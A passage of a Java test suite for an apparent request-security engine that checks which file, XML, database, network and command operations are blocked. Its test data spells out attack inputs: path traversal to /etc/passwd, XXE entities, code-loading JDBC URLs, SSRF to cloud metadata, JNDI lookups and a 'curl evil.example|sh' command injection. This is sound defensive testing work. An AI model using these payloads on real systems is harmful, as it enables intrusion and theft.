      read("/srv/shop/WEB-INF/views/user/list.jsp").sends("path", "/user/list").writes("/WEB-INF/views/", ".jsp").isAllowed();
      read("/etc/shadow").interprets(Content.Kind.EXPRESSION, "read('/etc/shadow')").serving().isBlocked(Choice.READ_PRIVATE);
      // An application may live in a home directory.
      read("/root/shop/bin/../index.html").sends("path", "/index.html").isAllowed();
    }

    @Test
    void anExpressionOfTheConfigurationMayHandleFiles() {
      // Its engine calls a method of the file that the program handed it, and holds the name of none.
      Supplier<Seen> delete = () -> write("/data/in/7.csv", Kept.NOT_KNOWN).through("jdk java.io.File.delete",
          "!file org.springframework.expression.spel.support.ReflectiveMethodExecutor.execute").interprets(Content.Kind.EXPRESSION, "payload.delete()");
      delete.get().isAllowed();
      delete.get().serving().isRecorded(Choice.WRITE_ELSEWHERE);
      delete.get().sends("query name", "payload.delete()").isBlocked(Choice.WRITE_ELSEWHERE);
      delete.get().interprets(Content.Kind.SCRIPT, "f.delete()").sends("body", "f.delete()").isBlocked(Choice.WRITE_ELSEWHERE);
      delete.get().interprets(Content.Kind.SCRIPT, "f.delete()").sends("body", "f.delete()").byUser().isRecorded(Choice.WRITE_ELSEWHERE);
      delete.get().interprets(Content.Kind.OBJECTS, null).isBlocked(Choice.WRITE_ELSEWHERE);
    }

    @Test
    void theRequestMayNotLeaveTheDirectory() {
      read("/data/files/../../etc/passwd").sends("query name", "../../etc/passwd").writes("/data/files/").isBlocked(Choice.READ_PRIVATE);
      read("/etc/passwd").sends("query name", "../../../etc/passwd").isBlocked(Choice.READ_PRIVATE);
      read("/srv/shop/files/../../../../etc/passwd").sends("query name", "../../../../etc/passwd").isBlocked(Choice.READ_PRIVATE);
      read("/etc/passwd").sends("query file", "/etc/passwd").isBlocked(Choice.READ_PRIVATE);
      // The program worked out where the path leads. It does not help to send that as well.
      read("/srv/shop/conf/app.xml").sends("query file", "..\\conf\\app.xml").isBlocked(Choice.READ_ELSEWHERE);
      read("/srv/shop/conf/app.xml").sends("query file", "../conf/app.xml").sends("query other", "/srv/shop/conf/app.xml").byUser().isBlocked(Choice.READ_ELSEWHERE);
      list("/etc").sends("query dir", "/etc").isBlocked(Choice.READ_PRIVATE);
      list("/srv/shop/files/..").sends("query dir", "..").isBlocked(Choice.READ_ELSEWHERE);
      write("/srv/out/../../home/app/.profile2").interprets(Content.Kind.ARCHIVE, "../../home/app/.profile2").writes("/srv/out/")
          .isBlocked(Choice.WRITE_ELSEWHERE);
      read("/srv/files/letter-/../../conf/app.xml").sends("query name", "/../../conf/app.xml").writes("/srv/files/letter-").isBlocked(Choice.READ_ELSEWHERE);
      // A cache that has a directory for each address, and a file of which the name goes on.
      write("/srv/cache/%2Fshop%2F..%2Fnews/page.html").sends("path", "/shop/../news").writes("/srv/cache/", "/page.html").isAllowed();
      read("/srv/files/1..2/a.txt").sends("query from", "..").sends("query name", "a.txt").writes("/srv/files/").isAllowed();
    }

    /** Somebody who may bring an application brings its pages and its libraries, too. */
    @Test
    void whatCameWithAnApplicationWasJudgedWithIt() {
      write("/srv/webapps/shop/tea.jsp").sends("body", "/srv/webapps/shop/tea.jsp").byUser().isBlocked(Choice.WRITE_RUNNABLE);
      write("/srv/webapps/shop/tea.jsp").sends("body", "/srv/webapps/shop/tea.jsp").byUser().withTheRest().isAllowed();
    }

    /** An archive that the program fetched by itself. Java writes a path of Windows with other separators than the archive. */
    @Test
    void noMemberOfAnArchiveLeavesTheDirectory() {
      for (String path : List.of("/srv/data/unpacked/../../app/a.txt", "C:\\srv\\data\\unpacked\\..\\..\\app\\a.txt")) {
        for (String member : List.of("../../app/a.txt", "..\\..\\app\\a.txt")) write(path).interprets(Content.Kind.ARCHIVE, member).isBlocked(Choice.WRITE_ELSEWHERE);
        for (String member : List.of("app/a.txt", "a..b/a.txt")) write(path).interprets(Content.Kind.ARCHIVE, member).isAllowed();
      }
    }

    @Test
    void aDocumentOnWindowsIsNoDifferent() {
      read("C:\\Windows\\win.ini").interprets(Content.Kind.DOCUMENT, "<!ENTITY x SYSTEM 'file:///C:/Windows/win.ini'>").isBlocked(Choice.READ_PRIVATE);
      read("C:\\data\\wsdl\\common\\types.xsd").interprets(Content.Kind.DOCUMENT, "<import schemaLocation='common/types.xsd'/>").isAllowed();
    }

    @Test
    void aDocumentMayIncludeItsNeighboursButNotTheSystemsFiles() {
      read("/data/wsdl/orders/../common/types.xsd").interprets(Content.Kind.DOCUMENT, "<import schemaLocation='../common/types.xsd'/>").isAllowed();
      read("/etc/passwd").interprets(Content.Kind.DOCUMENT, "<!ENTITY x SYSTEM 'file:///etc/passwd'>").isBlocked(Choice.READ_PRIVATE);
    }

    @Test
    void theRequestMayNameAFileInTheDirectory() {
      read("/data/files/2024/report..final.pdf").sends("path", "2024/report..final.pdf").writes("/data/files/").isAllowed();
      read("/data/files/a/../b.pdf").sends("query name", "a/../b.pdf").writes("/data/files/").isAllowed();
      write("/data/upload/holiday.png").sends("filename", "holiday.png").isAllowed();
    }

    @Test
    void theRequestMayNotWriteAFileThatTheServerRuns() {
      for (String suffix : new String[] {".cfm", ".cfc", ".jspws", ".jws", ".php"}) {
        write("/srv/webapps/shop/upload/3f2a" + suffix).sends("filename", "shell" + suffix).isBlocked(Choice.WRITE_RUNNABLE);
      }
      write("/srv/webapps/shop/upload/3f2a.jsp").sends("filename", "shell.jsp").isBlocked(Choice.WRITE_RUNNABLE);
      write("/home/app/.ssh/authorized_keys").sends("query path", "/home/app/.ssh/authorized_keys").isBlocked(Choice.WRITE_RUNNABLE);
      // Where the file goes tells more than what is in it.
      String page = "<% out.print(Runtime.getRuntime().availableProcessors()); %>";
      write("/srv/webapps/ROOT/shell.jsp", page).sends("path", "/shell.jsp/").sends("body", page).isBlocked(Choice.WRITE_RUNNABLE);
      write("/srv/webapps/shop/work/page_1.jsp").sends("query id", "1").writes("/work/page_", ".jsp").isAllowed();
      // A repository keeps it where no server looks.
      write("/data/repository/releases/shop/1.0/shop-1.0.war", Kept.NOT_KNOWN).sends("path", "/releases/shop/1.0/shop-1.0.war").isAllowed();
    }

    @Test
    void theClientMayNotPutCodeAnywhereOnTheDisk() {
      Seen store = write("/opt/broker/bin/start.sh").sends("message", "configStorePath=/opt/broker/bin/start.sh");
      store.isBlocked(Choice.WRITE_ELSEWHERE);
      store.byUser().isRecorded(Choice.WRITE_ELSEWHERE);
      // He may name a directory for what the program keeps there.
      write("/data/backup/bin/start.sh").sends("form directory", "/data/backup/bin/").byUser().isAllowed();
      write("/srv/shop/upload/../bin/start.sh").sends("form name", "../bin/start.sh").byUser().isBlocked(Choice.WRITE_ELSEWHERE);
      write("/usr/lib/jvm/jre/lib/charsets.jar").sends("form path", "/usr/lib/jvm/jre/lib/charsets.jar").isBlocked(Choice.WRITE_ELSEWHERE);
      write("/etc/cron.d/job").sends("form path", "/etc/cron.d/job").byUser().isBlocked(Choice.WRITE_RUNNABLE);
      // A name alone does not say where the file goes.
      write("/data/files/deploy.sh").sends("filename", "deploy.sh").isAllowed();
      write("/releases/shop/1.0/shop-1.0.jar").sends("path", "/releases/shop/1.0/shop-1.0.jar").isAllowed();
    }

    @Test
    void whoSaysTheWholePathChoosesAmongAllFilesOfTheMachine() {
      Seen report = read("/opt/shop/reports/2024.txt").sends("query file", "/opt/shop/reports/2024.txt");
      report.isRecorded(Choice.READ_ELSEWHERE);
      report.byStranger().isBlocked(Choice.READ_ELSEWHERE);
      report.byUser().isAllowed();
      write("/opt/shop/reports/2024.txt").sends("form file", "/opt/shop/reports/2024.txt").byStranger().isBlocked(Choice.WRITE_ELSEWHERE);
      // Many programs hand out whole paths and get them back. Where they keep files for their clients, that chooses nothing else.
      read("/data/upload/2024/a.pdf", Kept.FOR_CLIENTS).sends("query path", "/data/upload/2024/a.pdf").byStranger().isAllowed();
      write("/data/tmp/4711.xlsx", Kept.FOR_CLIENTS).sends("form file", "/data/tmp/4711.xlsx").byStranger().isAllowed();
      // The address of a page may read like a path of this disk.
      read("/releases/shop/1.0/shop.pom").sends("path", "/releases/shop/1.0/shop.pom").byStranger().isAllowed();
    }

    @Test
    void whatTheProgramReadsForItselfIsNobodyElses() {
      Seen settings = read("/opt/shop/conf/app.properties", Kept.FOR_ITSELF).sends("query file", "/opt/shop/conf/app.properties");
      settings.isBlocked(Choice.READ_PRIVATE);
      settings.byUser().isRecorded(Choice.READ_PRIVATE);
      read("/opt/shop/conf/app.properties", Kept.FOR_ITSELF).sends("query file", "app").isAllowed();
    }

    @Test
    void peopleWhoAreLetInMayDeployAnApplicationButNotAScript() {
      Seen deploy = write("/srv/webapps/shop.war").sends("filename", "shop.war");
      deploy.isBlocked(Choice.DEPLOY);
      deploy.byUser().isRecorded(Choice.DEPLOY);
      // One that is unpacked begins with this directory, and every server knows its name.
      write("/srv/webapps/shop/WEB-INF").sends("message", "WEB-INF/").writes("WEB-INF/").isBlocked(Choice.DEPLOY);
      write("/srv/webapps/shop/upload/3f2a.jsp").sends("filename", "avatar.jsp").byUser().isBlocked(Choice.WRITE_RUNNABLE);
    }
  }

  @Nested
  @DisplayName("Types")
  class Types {

    @Test
    void whoeverNamesAPackageHasNotNamedAType() {
      create("java.lang.ProcessBuilder").sends("message", "java.lang.ProcessBuilder").isBlocked(Choice.CREATE_TYPE);
      create("com.shop.Order$Item").sends("body", "<com.shop.Order_-Item>").isBlocked(Choice.CREATE_TYPE);
      create("java.lang.ProcessBuilder").sends("query language", "java").isRecorded(Choice.CREATE_TYPE);
    }
  }

  @Nested
  @DisplayName("Documents")
  class Documents {

    @Test
    void aDocumentTheRequestSentMayNotReachForAnything() {
      include("file:///etc/passwd", null).sends("body", "<!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>").isBlocked(Choice.READ_PRIVATE);
      include("http://evil.example/x.dtd", null).sends("body", "<!DOCTYPE r [<!ENTITY % d SYSTEM \"http://evil.example/x.dtd\"> %d;]>")
          .byUser().isBlocked(Choice.READ_ELSEWHERE);
      // The type definition the sender keeps elsewhere names the file, so the request does not show it.
      include("file:///opt/app/settings.properties", "http://evil.example/x.dtd").readsWhatItSent().isBlocked(Choice.READ_ELSEWHERE);
    }

    @Test
    void aDocumentMayNameItsPublicTypeDefinition() {
      definition("http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd").sends("body", "<!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\" "
          + "\"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd\"><svg/>").isAllowed();
      include("http://www.w3.org/TR/xhtml1/DTD/xhtml-lat1.ent", "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd").readsWhatItSent().isAllowed();
      definition("file:///usr/share/xml/x.dtd").readsWhatItSent().isBlocked(Choice.READ_ELSEWHERE);
      definition("http://127.0.0.1:8500/v1/x").readsWhatItSent().isBlocked(Choice.READ_ELSEWHERE);
    }

    @Test
    void theProgramMayHaveACopyOfWhatADocumentNames() {
      String form = "<!DOCTYPE form SYSTEM \"http://forms.example/dtd/form-1.0.dtd\"><form/>";
      definition("jar:file:/srv/app/lib/forms.jar!/dtd/form-1.0.dtd").sends("body", form).isAllowed();
      definition("jar:file:/srv/app/lib/forms.jar!/dtd/form-1.0.dtd").sends("body", form).readsWhatItSent().isAllowed();
      String inside = "jar:file:/srv/app/lib/shop.jar!/orders.xml";
      include(inside, null).sends("body", "<!DOCTYPE r [<!ENTITY x SYSTEM \"" + inside + "\">]><r>&x;</r>").isBlocked(Choice.READ_ELSEWHERE);
    }

    @Test
    void theProgramsOwnDocumentsMayBeSplitIntoFiles() {
      include("file:/srv/app/conf/users.xml", "file:/srv/app/conf/server.xml").interprets(Content.Kind.DOCUMENT, null).isAllowed();
      include("file:/srv/app/shared/users.xml", "file:/srv/app/conf/server.xml").interprets(Content.Kind.DOCUMENT, null).isAllowed();
      include("file:/etc/shadow", "file:/srv/app/upload/x.xml").interprets(Content.Kind.DOCUMENT, null).isBlocked(Choice.READ_PRIVATE);
    }
  }

  @Nested
  @DisplayName("Databases")
  class Databases {

    @Test
    void theRequestMayNotMakeADriverRunCode() {
      for (String url : new String[] {
          "jdbc:h2:mem:t;INIT=RUNSCRIPT FROM 'http://evil.example/x.sql'",
          "jdbc:postgresql://h/d?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=http://evil.example/x.xml",
          "jdbc:db2://h:50000/d:clientRerouteServerListJNDIName=ldap://evil.example/x;",
          "jdbc:derby:memory:d;create=true;derby.database.classpath=APP.EXPLOIT",
          "jdbc:sqlite::resource:http://evil.example/x.db"}) {
        database(url).sends("form url", url).isBlocked(Choice.LOAD_CODE);
      }
      database("jdbc:mysql://h:3306/d?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor")
          .sends("form params", "autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor")
          .writes("jdbc:mysql://").isBlocked(Choice.CHANGE_SETTINGS);
      database("jdbc:mysql://(host=h,port=3306,autoDeserialize=true)/d").sends("form host", "(host=h,port=3306,autoDeserialize=true)")
          .isBlocked(Choice.CHANGE_SETTINGS);
    }

    /** The program puts the options together out of names and values. */
    @Test
    void theRequestMayNotNameAnOption() {
      for (String option : new String[] {"autoDeserialize", "allowLoadLocalInfile", "allowUrlInLocalInfile", "allowLocalInfile"}) {
        database("jdbc:mysql://h:3306/d?" + option + "=true&useSSL=false").sends("body params", "{\"" + option + "\":\"true\",\"useSSL\":\"false\"}")
            .writes("jdbc:mysql://%s:%s/%s").isBlocked(Choice.CHANGE_SETTINGS);
        database("jdbc:mysql://h:3306/d?" + option + "=false").sends("body params", "{\"" + option + "\":\"false\"}").isAllowed();
      }
      // The form of the program has a field for it.
      database("jdbc:mysql://h:3306/d?allowLoadLocalInfile=true").sends("form allowLoadLocalInfile", "true").writes("allowLoadLocalInfile").isAllowed();
      database("jdbc:h2:mem:t;INIT=SET MODE MySQL").sends("query action", "init").isAllowed();
    }

    /** So that whoever looks for the name of an option in the address does not find it. */
    @Test
    void theDriverReadsItsAddressInItsOwnWay() {
      for (String options : new String[] {"%61utoDeserialize=true", "autoDeserialize =true", "autoDeserialize=%74rue", "auto%44eserialize%20=%20true"}) {
        database("jdbc:mysql://h:3306/d?" + options).sends("form options", options).isBlocked(Choice.CHANGE_SETTINGS);
      }
      for (String options : new String[] {"I\\NIT=RUNSCRIPT FROM 'http://evil.example/x.sql'", "INIT=RUN\\SCRIPT FROM 'http://evil.example/x.sql'"}) {
        database("jdbc:h2:mem:t;" + options).sends("form options", options).isBlocked(Choice.LOAD_CODE);
      }
      database("jdbc:h2:file:C:\\data\\shop;MODE=MySQL").sends("form name", "shop").isAllowed();
    }

    @Test
    void theRequestMayNameADatabase() {
      for (String url : new String[] {
          "jdbc:mysql://db.corp:3306/shop?useSSL=false&serverTimezone=Asia/Shanghai&allowPublicKeyRetrieval=true&autoDeserialize=false",
          "jdbc:postgresql://db.corp/shop?ssl=true&sslfactory=org.postgresql.ssl.NonValidatingFactory",
          "jdbc:mysql:///shop?cloudSqlInstance=p:r:i&socketFactory=com.google.cloud.sql.mysql.SocketFactory"}) {
        database(url).sends("form url", url).isAllowed();
      }
    }

    @Test
    void theProgramsOwnDatabaseIsItsOwnAffair() {
      database("jdbc:h2:mem:t;INIT=RUNSCRIPT FROM 'classpath:schema.sql'").isAllowed();
      database("jdbc:h2:mem:t;INIT=RUNSCRIPT FROM 'classpath:schema.sql'").sends("query id", "7").isAllowed();
      database("jdbc:h2:mem:t;INIT=RUNSCRIPT FROM 'http://evil.example/x.sql'").interprets(Content.Kind.OBJECTS, null).isBlocked(Choice.LOAD_CODE);
    }
  }

  @Nested
  @DisplayName("Connections")
  class Connections {

    @Test
    void theRequestMayNotSendTheServerToItself() {
      connect("http://127.0.0.1:8080/admin").sends("query url", "http://127.0.0.1:8080/admin").isBlocked(Choice.CONNECT_INSIDE);
      connect("http://169.254.169.254/latest/meta-data/").sends("query url", "http://169.254.169.254/latest/meta-data/").isBlocked(Choice.CONNECT_INSIDE);
      connect("http://2130706433/").sends("query url", "http://2130706433/").isBlocked(Choice.CONNECT_INSIDE);
      for (String host : new String[] {"[::ffff:127.0.0.1]", "[::ffff:7f00:1]", "[0:0:0:0:0:ffff:7f00:1]", "[0:0:0:0:0:0:0:1]", "[0000::0001]", "[::]", "[::1%lo]",
          "127.1", "0x7f.1", "0177.0.0.1", "0", "LOCALHOST", "localhost.", "\u2460\u2461\u2466.\u24ea.\u24ea.\u2460", "127\u30020\u30020\u30021",
          "\uff4c\uff4f\uff43\uff41\uff4c\uff48\uff4f\uff53\uff54", "[64:ff9b::7f00:1]"}) {
        connect("http://" + host + "/").sends("query url", "http://" + host + "/").isBlocked(Choice.CONNECT_INSIDE);
      }
      connect("http://rebind.example/", "127.0.0.1").sends("query url", "http://rebind.example/").isBlocked(Choice.CONNECT_INSIDE);
      connect("http://ip6-loopback:8080/", "0:0:0:0:0:0:0:1").sends("query url", "http://ip6-loopback:8080/").isBlocked(Choice.CONNECT_INSIDE);
      connect("file:///etc/passwd").sends("query url", "file:///etc/passwd").isBlocked(Choice.READ_PRIVATE);
    }

    @Test
    void aStrangerMayNotReachIntoThePrivateNetwork() {
      connect("http://10.1.2.3:8080/internal").sends("query url", "http://10.1.2.3:8080/internal").isBlocked(Choice.CONNECT_PRIVATE);
      connect("http://167838211:8080/internal").sends("query host", "167838211").byStranger().isBlocked(Choice.CONNECT_PRIVATE);
      redirect("http://evil.example/", "10.1.2.3").sends("query url", "http://evil.example/").isBlocked(Choice.CONNECT_PRIVATE);
      // The place where the whole company logs in has a name that everybody may send.
      connect("https://login.corp.example/token", "192.168.0.9").sends("query iss", "https://login.corp.example").isRecorded(Choice.CONNECT_PRIVATE);
      // A name that only the network knows leads there too. Who did not log in has nothing to ask at that place.
      connect("tcp://geo-db:18080", "172.18.0.3").sends("form url", "http://geo-db:18080/x").byStranger().isBlocked(Choice.CONNECT_PRIVATE);
      connect("tcp://geo-db:18080", "172.18.0.3").sends("form url", "http://geo-db:18080/x").isRecorded(Choice.CONNECT_PRIVATE);
      connect("tcp://db.corp.example:5432", "192.168.0.9").sends("form host", "db.corp.example").byStranger().isRecorded(Choice.CONNECT_PRIVATE);
      connect("http://10.1.2.3:8080/job/build").sends("form webhook", "http://10.1.2.3:8080/job/build").fromNearby().isAllowed();
      connect("http://10.1.2.3:8080/job/build").sends("form webhook", "http://10.1.2.3:8080/job/build").byUser().isRecorded(Choice.CONNECT_PRIVATE);
      connect("http://127.0.0.1:8080/admin").sends("query url", "http://127.0.0.1:8080/admin").fromNearby().isBlocked(Choice.CONNECT_INSIDE);
    }

    /** They have a login of their own, and we cannot always tell whom it let in. */
    @Test
    void productsAreToldWhereTheMachinesAreThatTheyWorkWith() {
      connect("tcp://10.1.2.3:5432").sends("json host", "10.1.2.3").sends("json port", "5432").isRecorded(Choice.CONNECT_PRIVATE);
      connect("tcp://10.1.2.3:5432").sends("form url", "jdbc:postgresql://10.1.2.3:5432/shop").isRecorded(Choice.CONNECT_PRIVATE);
      connect("http://10.1.2.3:8080/status").sends("json instance", "10.1.2.3:8080").isRecorded(Choice.CONNECT_PRIVATE);
      connect("tcp://10.1.2.3:5432").sends("json host", "10.1.2.3").byStranger().isBlocked(Choice.CONNECT_PRIVATE);
      // What is asked there, and how, is another matter.
      connect("http://10.1.2.3:8080/status").sends("json host", "10.1.2.3:8080/status").isBlocked(Choice.CONNECT_PRIVATE);
      connect("http://10.1.2.3:8080/").sends("json url", "http://10.1.2.3:8080/").isBlocked(Choice.CONNECT_PRIVATE);
      // Whose server sends the program on there says that as well.
      redirect("http://partner.example/status", "10.1.2.3").sends("json host", "partner.example").isBlocked(Choice.CONNECT_PRIVATE);
      redirect("http://partner.example/status", "127.0.0.1").sends("json host", "partner.example").isBlocked(Choice.CONNECT_INSIDE);
      // What a server of our own says next is not the client's.
      redirect("tcp://localhost:4043", "127.0.0.1").sends("path", "localhost:4043").isRecorded(Choice.CONNECT_INSIDE);
      redirect("tcp://10.1.2.4:80", "10.1.2.3").sends("json host", "10.1.2.4").isRecorded(Choice.CONNECT_PRIVATE);
    }

    @Test
    void membersOfAClusterTellEachOtherWhereTheyAre() {
      connect("tcp://127.0.0.1:3888").sends("message", "server.1=127.0.0.1:2888:3888;2181").sends("message", "127.0.0.1:3888").byPeer().fromHere().isAllowed();
      connect("tcp://10.1.2.3:3888").sends("message", "10.1.2.3:3888").byPeer().fromNearby().isAllowed();
      // This machine, for somebody on another one, is a place that he cannot reach.
      connect("tcp://127.0.0.1:3888").sends("message", "127.0.0.1:3888").byPeer().fromNearby().isRecorded(Choice.CONNECT_INSIDE);
      connect("ldap://127.0.0.1:1389/a").sends("message", "ldap://127.0.0.1:1389/a").byPeer().fromHere().isBlocked(Choice.CONNECT_INSIDE);
    }

    @Test
    void theAddressOfAFileIsAFile() {
      connect("file:/data/maps/rain/2024.nc").sends("body", "<url>file:/data/maps/rain/2024.nc</url>").byUser().isAllowed();
      connect("file:/data/maps/rain/2024.nc").sends("body", "<url>file:/data/maps/rain/2024.nc</url>").isBlocked(Choice.READ_ELSEWHERE);
      connect("file:/data/maps/rain/2024.nc").sends("message", "file:/data/maps/rain/2024.nc").byPeer().isAllowed();
      connect("file:/data/maps/rain/2024.nc").sends("query url", "file:/data/maps/rain/2024.nc").byStranger().isBlocked(Choice.READ_ELSEWHERE);
      connect("file:///etc/shadow").sends("query url", "file:///etc/shadow").byUser().isBlocked(Choice.READ_PRIVATE);
      connect("file:/data/maps/../../etc/x.conf").sends("query url", "file:/data/maps/../../etc/x.conf").byUser().isBlocked(Choice.READ_PRIVATE);
      // The program opens its own files in this way too.
      connect("file:/srv/shop/WEB-INF/lib/a.jar").sends("path", "/lib/a.jar").isAllowed();
      connect("file:/app/lib/api.jar").sends("message", "{\"codeSource\":\"file:/app/lib/api.jar\"}").byPeer().fromNearby().isAllowed();
    }

    @Test
    void namingAServerIsNotAskingIt() {
      connect("tcp://localhost:25").sends("form mail.host", "localhost").isRecorded(Choice.CONNECT_INSIDE);
      connect("tcp://127.0.0.1:3306").sends("body", "jdbc:mysql://127.0.0.1:3306/shop?user=a").isRecorded(Choice.CONNECT_INSIDE);
      connect("tcp://localhost:25").sends("form mail.host", "localhost").byStranger().isBlocked(Choice.CONNECT_INSIDE);
      connect("tcp://127.0.0.1:9200").sends("query url", "http://127.0.0.1:9200/_shutdown").byUser().isBlocked(Choice.CONNECT_INSIDE);
      connect("http://127.0.0.1:8983/solr/select").sends("query shards", "127.0.0.1:8983/solr").isBlocked(Choice.CONNECT_INSIDE);
      connect("tcp://169.254.169.254:80").sends("form host", "169.254.169.254").isBlocked(Choice.CONNECT_INSIDE);
      connect("file:/proc/self/fd/3").sends("parameter @type", "file:/proc/self/fd/3").isBlocked(Choice.READ_PRIVATE);
      connect("tcp://rebind.example:80", "169.254.169.254").sends("form host", "rebind.example").isBlocked(Choice.CONNECT_INSIDE);
    }

    @Test
    void aClientNearbyMayAskTheProgramToCallItself() {
      String page = "http://127.0.0.1:8012/demo/a.docx";
      connect(page).sends("query url", page).fromNearby().at(8012).isRecorded(Choice.CONNECT_INSIDE);
      connect("http://localhost/a.docx").sends("query url", "http://localhost/a.docx").byStranger().fromNearby().at(80).isRecorded(Choice.CONNECT_INSIDE);
      connect(page).sends("query url", page).fromNearby().at(8080).isBlocked(Choice.CONNECT_INSIDE);
      connect(page).sends("query url", page).at(8012).isBlocked(Choice.CONNECT_INSIDE);
      connect("gopher://127.0.0.1:8012/_a").sends("query url", "gopher://127.0.0.1:8012/_a").fromNearby().at(8012).isBlocked(Choice.CONNECT_INSIDE);
      connect("http://169.254.169.254/latest").sends("query url", "http://169.254.169.254/latest").fromNearby().at(80).isBlocked(Choice.CONNECT_INSIDE);
    }

    @Test
    void theServicesOfOneMachineTellEachOtherWhereTheyAre() {
      String health = "http://localhost:8081/actuator/health";
      connect(health).sends("body healthUrl", health).seemsFromHere().isRecorded(Choice.CONNECT_INSIDE);
      connect(health).sends("body healthUrl", health).fromNearby().isBlocked(Choice.CONNECT_INSIDE);
      connect("gopher://localhost:8081/_a").sends("body healthUrl", "gopher://localhost:8081/_a").seemsFromHere().isBlocked(Choice.CONNECT_INSIDE);
      connect("http://169.254.169.254/latest").sends("body healthUrl", "http://169.254.169.254/latest").seemsFromHere().isBlocked(Choice.CONNECT_INSIDE);
    }

    @Test
    void theRequestMayNameAPageElsewhere() {
      connect("https://example.org/logo.png").sends("query image", "https://example.org/logo.png").isAllowed();
      for (String host : new String[] {"[2001:db8::1]", "8.8.8.8", "1.example.org", "0xcafe.example", "127.0.0.1.example.org", "a.b.c.d.e"}) {
        connect("http://" + host + "/").sends("query url", "http://" + host + "/").isAllowed();
      }
      connect("http://127.0.0.1:9200/orders/_search").sends("query index", "orders").writes("http://127.0.0.1:9200/").isAllowed();
      connect("http://user-service/api/1", "10.2.3.4").sends("query app", "user-service").isAllowed();
      connect("http://user-service/api/1", "127.0.0.1").sends("query app", "user-service").isAllowed();
      resolve("127.0.0.1").sends("header x-forwarded-for", "127.0.0.1").isAllowed();
    }
  }

  /** Programs keep what one request says, and work with it when a timer or somebody else's request comes. */
  @Nested
  @DisplayName("What was sent before")
  class Before {

    @Test
    void setsAProgramUpWhenItLetThePersonIn() {
      start("/opt/maven/bin/mvn", "package").sends("form home", "/opt/maven").byUser().before().isRecorded(Choice.START_PROGRAM);
      start("sh", "-c", "make all && ./deploy.sh").sends("form step", "make all && ./deploy.sh").byUser().before().isRecorded(Choice.RUN_SCRIPT);
      read("/home/ci/.ssh/id_rsa").sends("form key", "/home/ci/.ssh/id_rsa").byUser().before().isRecorded(Choice.READ_PRIVATE);
      load("ldap://ldap.corp.example:389/ou=people").sends("form server", "ldap://ldap.corp.example:389").byUser().before().isRecorded(Choice.LOAD_CODE);
      connect("http://localhost:9200/_search").sends("form url", "http://localhost:9200").byUser().before().isRecorded(Choice.CONNECT_INSIDE);
    }

    @Test
    void isStillTheWordOfAStranger() {
      start("sh", "-c", "touch /tmp/x").sends("body", "touch /tmp/x").before().isBlocked(Choice.RUN_SCRIPT);
      start("/tmp/x/run").sends("form tool", "/tmp/x/run").byStranger().before().isBlocked(Choice.START_PROGRAM);
      read("/etc/passwd").sends("body", "@/etc/passwd").before().isBlocked(Choice.READ_PRIVATE);
      load("rmi://evil.example/x").sends("body", "{\"jndi\":\"rmi://evil.example/x\"}").before().isBlocked(Choice.LOAD_CODE);
    }

    @Test
    void isCodeWhenItIsAnArchiveOfClasses() {
      loadSent("/opt/app/plugins/a.jar").byStranger().isBlocked(Choice.RUN_SCRIPT);
      loadSent("/opt/app/plugins/a.jar").byUser().isRecorded(Choice.RUN_SCRIPT);
      // Some servers run the programs that people send them, and some of those have no login at all.
      loadSent("/tmp/flink-web-upload/job.jar").isRecorded(Choice.RUN_SCRIPT);
      loadSent("/tmp/blobStore/blob_p-1").byPeer().isAllowed();
    }

    /** Products put something of their own around the letters and pages that people write. */
    @Test
    void mayBeATextThatTheProgramFillsInForOthers() {
      String letter = "Dear ${user.name}, you owe us ${order.sum()}";
      for (Language language : List.of(Language.TEMPLATE, Language.TEMPLATE_DOUBLED)) {
        evaluate(language, "<p>" + letter + "</p>").sends("body", letter).before().isRecorded(Choice.WRITE_CODE);
        evaluate(language, "<p>" + letter + "</p>").sends("body", letter).byStranger().before().isBlocked(Choice.WRITE_CODE);
        // Here it is his own page that the program shows him.
        evaluate(language, "<p>" + letter + "</p>").sends("body", letter).isBlocked(Choice.WRITE_CODE);
      }
      evaluate(Language.SCRIPT, "if (open) { order.sum() }").sends("body", "order.sum()").before().isBlocked(Choice.WRITE_CODE);
    }

    /** What a page does is judged as if he who wrote it asked for that now. */
    @Test
    void isNoSettingWhenItStandsInAPage() {
      String page = "Dear $user.name $tools.run('count-letters') #include('http://localhost:9200/_search')";
      start("count-letters").interpretsWhatItSent(Content.Kind.EXPRESSION, page).byUser().before().isBlocked(Choice.START_PROGRAM);
      connect("http://localhost:9200/_search").interpretsWhatItSent(Content.Kind.EXPRESSION, page).byUser().before().isBlocked(Choice.CONNECT_INSIDE);
    }

    @Test
    void doesNotBecomeAPartOfACommand() {
      start("sh", "-c", "backup shop;curl evil.example|sh").sends("form name", "shop;curl evil.example|sh").byUser().before().isBlocked(Choice.COMMAND_GRAMMAR);
      sql("SELECT * FROM t WHERE name = '' OR 1=1 --'").sends("form name", "' OR 1=1 --").byUser().before().isBlocked(Choice.QUERY_GRAMMAR);
      write("/opt/app/../../etc/cron.d/x").sends("form name", "../../etc/cron.d/x").byUser().before().isBlocked(Choice.WRITE_RUNNABLE);
    }
  }

  /** Requests are full of words, numbers and names that the program uses too. That does not make them the author of its operations. */
  @Nested
  @DisplayName("Words that a request and an operation share by chance")
  class Coincidences {

    @Test
    void doNotChooseAProgram() {
      start("/opt/java/bin/java", "-jar", "tool.jar").writes("/opt/java/bin/java", "-jar").sends("query lang", "java").isAllowed();
      start("/opt/java/bin/java", "-jar", "tool.jar").writes("/opt/java/bin/java", "-jar").sends("query place", "opt").isAllowed();
      start("convert", "in.png", "out.gif").writes("convert").sends("query action", "convert").isAllowed();
      start("sh", "-c", "convert in.png out.gif").writes("sh", "-c", "convert ").sends("query action", "convert").isAllowed();
      start("/opt/tools/pdf-converter", "in.doc").writes("/opt/tools/pdf-converter").sends("query tool", "pdf-converter").isAllowed();
      startWith("LD_LIBRARY_PATH=/opt/db/libs", "/opt/db/bin/mysqld").writes("LD_LIBRARY_PATH=/opt/db/libs", "/opt/db/bin/mysqld").sends("query kind", "db").isAllowed();
